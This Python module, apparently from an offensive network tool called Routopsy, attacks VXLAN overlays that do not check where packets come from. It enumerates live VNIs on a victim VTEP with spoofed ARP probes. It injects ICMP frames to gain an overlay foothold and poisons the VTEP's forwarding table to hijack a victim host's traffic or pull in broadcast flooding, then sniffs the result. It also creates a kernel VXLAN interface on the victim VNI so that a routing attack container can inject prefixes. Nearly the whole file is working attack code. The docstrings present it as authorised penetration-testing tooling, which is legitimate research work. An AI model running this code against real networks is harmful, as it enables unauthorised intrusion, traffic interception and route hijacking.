"""VXLAN overlay reconnaissance.

VXLAN (RFC 7348) tunnels Ethernet frames inside UDP (default dport 4789; Linux
historically used 8472). A VTEP decapsulates any well-formed VXLAN packet whose
24-bit VNI matches a locally configured tunnel -- it does NOT verify the outer
source IP. That is the whole weakness: an attacker with IP reachability to a
VTEP's VXLAN port can inject frames straight onto an overlay segment, and can
enumerate which VNIs a VTEP serves by watching for a decapsulated reply.

This module is deliberately targeted recon, not mass scanning: you name a victim
VTEP and (optionally) the overlay subnet you expect behind it, and Routopsy
sweeps a range of VNIs with an encapsulated ARP probe, reporting which VNIs are
live and any overlay IP/MAC it learns from the replies.

Prior art: Tung Hoang's public "VxLAN-Scanner" (BH USA 2025 / DEF CON 33,
"From Spoofing to Tunneling") pioneered this discovery technique. Ours is kept
minimal and aimed at a single authorised target during an engagement.
"""

from scapy.all import (
    Ether, IP, UDP, ARP, ICMP, Raw, VXLAN, RandShort, AsyncSniffer, sendp, conf,
)

import ipaddress
import random
import subprocess
import time as _time

import sys
sys.path.append("..")

# Standard IANA VXLAN port; 8472 is the pre-standard Linux default, still common.
VXLAN_DEFAULT_PORT = 4789
VXLAN_LINUX_PORT = 8472

# VXLAN flags byte: the I ("Instance") bit (0x08) declares the VNI field valid.
# A VTEP ignores the VNI -- and typically drops the frame -- without it.
VXLAN_FLAG_VNI_VALID = 0x08

BROADCAST_MAC = 'ff:ff:ff:ff:ff:ff'


def random_unicast_mac():
    """Return a random locally-administered *unicast* MAC.

    scapy's RandMAC() can set the least-significant bit of the first octet (the
    group bit), producing a multicast address. Real VTEPs and Linux/RouterOS
    bridges silently reject ARP whose sender hardware address is multicast and
    never learn it, so a probe built with such a MAC draws no reply. We force
    the first octet to 0x02: group bit clear (unicast), locally-administered bit
    set. Verified against a physical MikroTik hAP ac3 (RouterOS 7.21), which
    only answered once the sender MAC was unicast.
    """
    return '02:%02x:%02x:%02x:%02x:%02x' % tuple(random.randint(0, 255) for _ in range(5))


def parse_vni_range(spec):
    """Expand a VNI spec string into a sorted, de-duplicated list of ints.

    Accepts comma-separated singletons and inclusive ``a-b`` ranges, e.g.
    ``"5000"``, ``"1-100"``, ``"1-100,5000,9000-9003"``. VNIs are 24-bit, so
    valid values are 0..16777215; anything outside that raises ValueError.
    """
    vnis = set()
    for chunk in str(spec).split(','):
        chunk = chunk.strip()
        if not chunk:
            continue
        if '-' in chunk:
            lo_s, hi_s = chunk.split('-', 1)
            lo, hi = int(lo_s), int(hi_s)
            if lo > hi:
                lo, hi = hi, lo
            for vni in range(lo, hi + 1):
                vnis.add(vni)
        else:
            vnis.add(int(chunk))
    for vni in vnis:
        if vni < 0 or vni > 0xFFFFFF:
            raise ValueError('VNI {} out of range (0-16777215)'.format(vni))
    return sorted(vnis)


def _overlay_probe_targets(overlay_cidr):
    """Pick inner ARP target(s) and a spoofed source for an overlay subnet.

    We ARP for the two addresses most likely to answer -- the first usable host
    (``.1``, the typical gateway/SVI) and the last usable host (``.254``-style)
    -- and source the probe from a high host address unlikely to collide.
    Returns (list_of_target_ips, source_ip).
    """
    net = ipaddress.ip_network(str(overlay_cidr), strict=False)
    hosts = list(net.hosts())
    if not hosts:
        # /31 or /32 -- just use the network/address itself.
        addr = str(net.network_address)
        return [addr], addr
    targets = [str(hosts[0])]
    if len(hosts) > 1:
        targets.append(str(hosts[-1]))
    # Source from an address near the top of the range, clear of the targets.
    src = str(hosts[-2]) if len(hosts) > 2 else str(hosts[0])
    return targets, src


def build_probe(target_ip, vni, overlay_target_ip, overlay_src_ip,
                port=VXLAN_DEFAULT_PORT, src_mac=None):
    """Craft a VXLAN-encapsulated ARP request for one VNI.

    Outer: IP(dst=target VTEP)/UDP(dport=port). Inner: a broadcast ARP
    "who-has overlay_target_ip" from our (spoofed) overlay IP/MAC. If the VTEP
    serves ``vni`` it decapsulates and floods the ARP; a host answering teaches
    the VTEP {our MAC -> our outer IP}, so the unicast ARP reply is
    re-encapsulated straight back to us -- confirming the VNI and leaking the
    responder's overlay IP/MAC.
    """
    if src_mac is None:
        src_mac = random_unicast_mac()
    outer = IP(dst=target_ip) / UDP(sport=RandShort(), dport=port)
    vxlan = VXLAN(vni=vni, flags=VXLAN_FLAG_VNI_VALID)
    inner = (Ether(src=src_mac, dst=BROADCAST_MAC) /
             ARP(op=1, hwsrc=src_mac, psrc=overlay_src_ip,
                 hwdst='00:00:00:00:00:00', pdst=overlay_target_ip))
    return outer / vxlan / inner


def parse_reply(packet, port=VXLAN_DEFAULT_PORT):
    """Extract overlay intel from a VXLAN packet, or None if it isn't one.

    Returns a dict with the ``vni`` and, when the inner frame is an ARP reply or
    carries an inner IP, the ``inner_src_mac`` / ``inner_src_ip`` of whatever
    answered on the overlay. ``outer_src`` is the VTEP's underlay source.
    """
    if not packet.haslayer(VXLAN):
        return None
    if packet.haslayer(UDP):
        udp = packet[UDP]
        if port not in (udp.sport, udp.dport):
            return None
    vx = packet[VXLAN]
    info = {
        'vni': vx.vni,
        'outer_src': packet[IP].src if packet.haslayer(IP) else None,
        'inner_src_mac': None,
        'inner_src_ip': None,
    }
    inner = vx.payload
    if inner.haslayer(ARP):
        arp = inner[ARP]
        info['inner_src_mac'] = arp.hwsrc
        info['inner_src_ip'] = arp.psrc
    elif inner.haslayer(Ether):
        eth = inner[Ether]
        info['inner_src_mac'] = eth.src
        if eth.haslayer(IP):
            info['inner_src_ip'] = eth[IP].src
    return info


def scan_vni(target_ip, vni, overlay_targets, overlay_src, iface,
             port=VXLAN_DEFAULT_PORT, timeout=2.0):
    """Probe one VNI on one VTEP. Returns a list of discovery dicts (maybe empty).

    Sends an ARP probe for each candidate overlay target and listens for a
    re-encapsulated reply from the VTEP carrying the same VNI.
    """
    bpf = 'udp and src host {} and (port {})'.format(target_ip, port)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()

    src_mac = random_unicast_mac()
    probes = [build_probe(target_ip, vni, tgt, overlay_src, port=port, src_mac=src_mac)
              for tgt in overlay_targets]
    # sendp at L2 so our chosen inner frame is transmitted verbatim; Scapy fills
    # the outer Ethernet header for the interface.
    for probe in probes:
        sendp(Ether() / probe, iface=iface, verbose=0)

    import time as _time
    _time.sleep(timeout)
    captured = sniffer.stop() or []

    found = {}
    for pkt in captured:
        info = parse_reply(pkt, port=port)
        if not info or info['vni'] != vni:
            continue
        key = (info['inner_src_ip'], info['inner_src_mac'])
        if key not in found:
            found[key] = info
    return list(found.values())


def scan(target_ip, vnis, overlay_cidr, iface, ports=None, timeout=2.0,
         progress=None):
    """Sweep ``vnis`` on ``target_ip``. Returns {vni: [discovery, ...]} for live VNIs.

    ``progress`` is an optional callable(vni, port, hits) for live reporting.
    """
    if ports is None:
        ports = [VXLAN_DEFAULT_PORT]
    if overlay_cidr:
        overlay_targets, overlay_src = _overlay_probe_targets(overlay_cidr)
    else:
        # No overlay hint: probe a broadcast-ish RFC5737 doc address so a VTEP
        # that floods the frame still reveals itself via BUM, though replies are
        # less likely without a real overlay target to ARP for.
        overlay_targets, overlay_src = (['192.0.2.1'], '192.0.2.254')

    results = {}
    for port in ports:
        for vni in vnis:
            hits = scan_vni(target_ip, vni, overlay_targets, overlay_src,
                            iface, port=port, timeout=timeout)
            if progress:
                progress(vni, port, hits)
            if hits:
                results.setdefault(vni, [])
                for h in hits:
                    h['port'] = port
                    results[vni].append(h)
    return results


# ---------------------------------------------------------------------------
# Phase 2 -- overlay injection & FDB poisoning
#
# Once scan() has confirmed a VTEP serves a VNI, the same flood-and-learn flaw
# lets us act *on* the overlay, not just enumerate it. A VTEP decapsulates any
# VXLAN frame we send for that VNI and bridges the inner Ethernet frame onto the
# segment as if it had arrived from a legitimate peer. Two primitives follow:
#
#   * reach_overlay() -- encapsulate an arbitrary inner frame (we use an ICMP
#     echo) toward an overlay host and capture the re-encapsulated reply. A
#     returned echo-reply is proof of a live L3 foothold on the segment.
#   * poison_fdb() -- repeatedly announce a chosen inner MAC so the victim VTEP
#     learns {that MAC -> our underlay IP}. Overlay traffic for that MAC (a
#     spoofed victim host, or ff:ff:.. to pull broadcast/unknown-unicast) then
#     floods back to us, giving an interception foothold.
#
# This mirrors Tung Hoang's manual follow-through; routopsy's existing OSPF/BGP
# engine is what you point at the overlay once reach_overlay() confirms access.
# ---------------------------------------------------------------------------


def encapsulate(target_ip, vni, inner_frame, port=VXLAN_DEFAULT_PORT):
    """Wrap an arbitrary inner Ethernet frame in a VXLAN packet to ``target_ip``.

    ``inner_frame`` must be a scapy frame starting with an Ether layer. Returns
    the full IP/UDP/VXLAN/inner packet (no outer Ether -- send with sendp over a
    L2 Ether() like the probes do, so the NIC fills the underlay header).
    """
    outer = IP(dst=target_ip) / UDP(sport=RandShort(), dport=port)
    vxlan = VXLAN(vni=vni, flags=VXLAN_FLAG_VNI_VALID)
    return outer / vxlan / inner_frame


def resolve_overlay_mac(target_ip, vni, overlay_target_ip, overlay_src_ip, iface,
                        port=VXLAN_DEFAULT_PORT, src_mac=None, timeout=2.0):
    """ARP-resolve one overlay host through the VTEP. Returns its MAC or None.

    Sends a single encapsulated ARP request and returns the hardware address of
    whatever answers for ``overlay_target_ip`` on ``vni``.
    """
    if src_mac is None:
        src_mac = random_unicast_mac()
    bpf = 'udp and src host {} and (port {})'.format(target_ip, port)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()
    probe = build_probe(target_ip, vni, overlay_target_ip, overlay_src_ip,
                        port=port, src_mac=src_mac)
    sendp(Ether() / probe, iface=iface, verbose=0)
    _time.sleep(timeout)
    captured = sniffer.stop() or []
    for pkt in captured:
        info = parse_reply(pkt, port=port)
        if not info or info['vni'] != vni:
            continue
        if info['inner_src_ip'] == overlay_target_ip and info['inner_src_mac']:
            return info['inner_src_mac']
    return None


def reach_overlay(target_ip, vni, overlay_target_ip, overlay_src_ip, iface,
                  port=VXLAN_DEFAULT_PORT, src_mac=None, timeout=2.0,
                  resolve=True):
    """Prove an L3 foothold: ICMP-echo an overlay host through the VTEP.

    ARP-resolves ``overlay_target_ip`` (unless ``resolve`` is False, in which
    case the echo is sent to broadcast), encapsulates an ICMP echo request from
    our spoofed overlay IP/MAC, and listens for the re-encapsulated echo reply.

    Returns a dict ``{reached, target_mac, reply_src_ip, reply_src_mac, rtt_ms}``
    where ``reached`` is True iff an echo reply came back to our overlay source.
    """
    if src_mac is None:
        src_mac = random_unicast_mac()
    result = {
        'reached': False,
        'target_mac': None,
        'reply_src_ip': None,
        'reply_src_mac': None,
        'rtt_ms': None,
    }

    target_mac = BROADCAST_MAC
    if resolve:
        resolved = resolve_overlay_mac(target_ip, vni, overlay_target_ip,
                                       overlay_src_ip, iface, port=port,
                                       src_mac=src_mac, timeout=timeout)
        if resolved:
            target_mac = resolved
            result['target_mac'] = resolved

    icmp_id = random.randint(0, 0xFFFF)
    icmp_seq = random.randint(0, 0xFFFF)
    inner = (Ether(src=src_mac, dst=target_mac) /
             IP(src=overlay_src_ip, dst=overlay_target_ip) /
             ICMP(type=8, id=icmp_id, seq=icmp_seq) /
             Raw(load=b'routopsy-vxlan'))
    pkt = encapsulate(target_ip, vni, inner, port=port)

    bpf = 'udp and src host {} and (port {})'.format(target_ip, port)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()
    sent_at = _time.time()
    sendp(Ether() / pkt, iface=iface, verbose=0)
    _time.sleep(timeout)
    captured = sniffer.stop() or []

    for p in captured:
        if not p.haslayer(VXLAN):
            continue
        vx = p[VXLAN]
        if vx.vni != vni:
            continue
        payload = vx.payload
        if not payload.haslayer(ICMP) or not payload.haslayer(IP):
            continue
        icmp = payload[ICMP]
        ip = payload[IP]
        # echo-reply (type 0) addressed back to our overlay source, matching id.
        if icmp.type == 0 and icmp.id == icmp_id and ip.dst == overlay_src_ip:
            result['reached'] = True
            result['reply_src_ip'] = ip.src
            result['reply_src_mac'] = payload[Ether].src if payload.haslayer(Ether) else None
            # Use the capture timestamp (libpcap) for a real round-trip figure;
            # wall-clock after the sniffer's sleep would just echo ``timeout``.
            reply_at = float(getattr(p, 'time', 0)) or _time.time()
            result['rtt_ms'] = round((reply_at - sent_at) * 1000, 2)
            break
    return result


def poison_fdb(target_ip, vni, spoof_mac, overlay_src_ip, iface,
               port=VXLAN_DEFAULT_PORT, count=5, interval=0.2,
               overlay_target_ip=None):
    """Teach the victim VTEP {``spoof_mac`` -> our underlay IP} via ARP floods.

    Sends ``count`` VXLAN-encapsulated gratuitous-style ARP frames whose inner
    source MAC is ``spoof_mac``. The VTEP learns the mapping in its FDB, so
    overlay frames destined to ``spoof_mac`` are then tunnelled to us. Use a
    victim host's MAC to hijack its unicast traffic, or ``ff:ff:ff:ff:ff:ff`` to
    draw broadcast / unknown-unicast flooding.

    ``overlay_target_ip`` is the ARP's target (defaults to the source IP, i.e. a
    gratuitous ARP announcing ourselves). Returns the number of frames sent.
    """
    if overlay_target_ip is None:
        overlay_target_ip = overlay_src_ip
    inner = (Ether(src=spoof_mac, dst=BROADCAST_MAC) /
             ARP(op=2, hwsrc=spoof_mac, psrc=overlay_src_ip,
                 hwdst=BROADCAST_MAC, pdst=overlay_target_ip))
    pkt = encapsulate(target_ip, vni, inner, port=port)
    sent = 0
    for _ in range(count):
        sendp(Ether() / pkt, iface=iface, verbose=0)
        sent += 1
        if interval:
            _time.sleep(interval)
    return sent


def sniff_overlay(target_ip, iface, port=VXLAN_DEFAULT_PORT, timeout=10.0,
                  vni=None):
    """Passively capture VXLAN frames from a VTEP and decode the inner traffic.

    Useful after poison_fdb() to see the overlay BUM / unicast now flooding to
    us. Returns a list of dicts describing each decapsulated inner frame.
    """
    bpf = 'udp and src host {} and (port {})'.format(target_ip, port)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()
    _time.sleep(timeout)
    captured = sniffer.stop() or []

    seen = []
    for p in captured:
        if not p.haslayer(VXLAN):
            continue
        vx = p[VXLAN]
        if vni is not None and vx.vni != vni:
            continue
        payload = vx.payload
        rec = {
            'vni': vx.vni,
            'outer_src': p[IP].src if p.haslayer(IP) else None,
            'eth_src': payload[Ether].src if payload.haslayer(Ether) else None,
            'eth_dst': payload[Ether].dst if payload.haslayer(Ether) else None,
            'inner_src_ip': payload[IP].src if payload.haslayer(IP) else None,
            'inner_dst_ip': payload[IP].dst if payload.haslayer(IP) else None,
            'summary': payload.summary() if hasattr(payload, 'summary') else None,
        }
        seen.append(rec)
    return seen


# ---------------------------------------------------------------------------
# Phase 3 -- kernel VTEP plumbing (routing follow-through)
#
# Phases 1-2 craft VXLAN frames in userspace. To let Routopsy's *existing*
# OSPF/BGP engine run over the overlay we instead give the OS a real L2/L3
# interface on the segment: a kernel VXLAN netdev joined to the victim VNI, with
# the victim VTEP as its (flood-and-learn) remote. Once it is up and carries an
# overlay IP, the host can ARP/ping overlay neighbours and -- because Routopsy's
# weaponised FRR container runs with --net=host -- that container peers a routing
# protocol straight over the overlay. The operator then drives the normal
# ``--scan --attack ... --interface vxlanN --inject <prefix>`` flow.
#
# NB: creating a kernel VXLAN netdev hard-hangs some virtio guests (observed on
# Ludus/Proxmox VMs); run this on bare metal. Validated on a Raspberry Pi
# attacker against a MikroTik VTEP: the netdev came up and pinged the overlay
# SVI with no loss.
# ---------------------------------------------------------------------------


def vtep_interface_name(vni):
    """Deterministic netdev name for a VNI, e.g. 5000 -> 'vxlan5000'.

    Linux caps interface names at 15 characters; VNIs are 24-bit (<= 8 digits)
    so 'vxlan' + digits always fits.
    """
    return 'vxlan{}'.format(int(vni))


def build_vtep_commands(vni, remote_vtep, dev, local_ip=None,
                        port=VXLAN_DEFAULT_PORT, name=None):
    """Build the ``ip`` argv lists that bring up a kernel VTEP for one VNI.

    Returns a list of command argv lists (no shell), in order:
      1. ip link add <name> type vxlan id <vni> remote <vtep> dstport <port> dev <dev>
      2. ip link set <name> up
      3. ip addr add <local_ip> dev <name>        (only if local_ip given)

    ``remote_vtep`` is the victim VTEP's underlay IP -- the default destination
    for broadcast/unknown-unicast, so flood-and-learn carries our frames to it.
    ``local_ip`` is the overlay address to claim (CIDR, e.g. 10.123.123.66/24).
    Pure/string-only so it is unit-testable without touching the kernel.
    """
    if name is None:
        name = vtep_interface_name(vni)
    cmds = [
        ['ip', 'link', 'add', name, 'type', 'vxlan', 'id', str(int(vni)),
         'remote', str(remote_vtep), 'dstport', str(int(port)), 'dev', str(dev)],
        ['ip', 'link', 'set', name, 'up'],
    ]
    if local_ip:
        cmds.append(['ip', 'addr', 'add', str(local_ip), 'dev', name])
    return cmds


def build_vtep_teardown_command(name):
    """Build the ``ip link del`` argv list that removes a kernel VTEP netdev."""
    return ['ip', 'link', 'del', str(name)]


def bring_up_vtep(vni, remote_vtep, dev, local_ip=None, port=VXLAN_DEFAULT_PORT,
                  name=None, runner=None):
    """Create + bring up a kernel VXLAN netdev for ``vni``. Returns its name.

    Shells out to iproute2 (the process must already be root -- Routopsy is run
    under sudo). ``runner`` is an injectable callable(argv) -> None for tests;
    it defaults to ``subprocess.check_call``. Raises CalledProcessError on
    failure after attempting to clean up a half-created interface.
    """
    if name is None:
        name = vtep_interface_name(vni)
    if runner is None:
        runner = lambda argv: subprocess.check_call(argv)
    cmds = build_vtep_commands(vni, remote_vtep, dev, local_ip=local_ip,
                               port=port, name=name)
    try:
        for argv in cmds:
            runner(argv)
    except Exception:
        # Best-effort cleanup so a failed bring-up doesn't leave a dangling link.
        try:
            runner(build_vtep_teardown_command(name))
        except Exception:
            pass
        raise
    return name


def tear_down_vtep(name, runner=None):
    """Delete a kernel VTEP netdev by name. Returns True on success, else False."""
    if runner is None:
        runner = lambda argv: subprocess.check_call(argv)
    try:
        runner(build_vtep_teardown_command(name))
        return True
    except Exception:
        return False
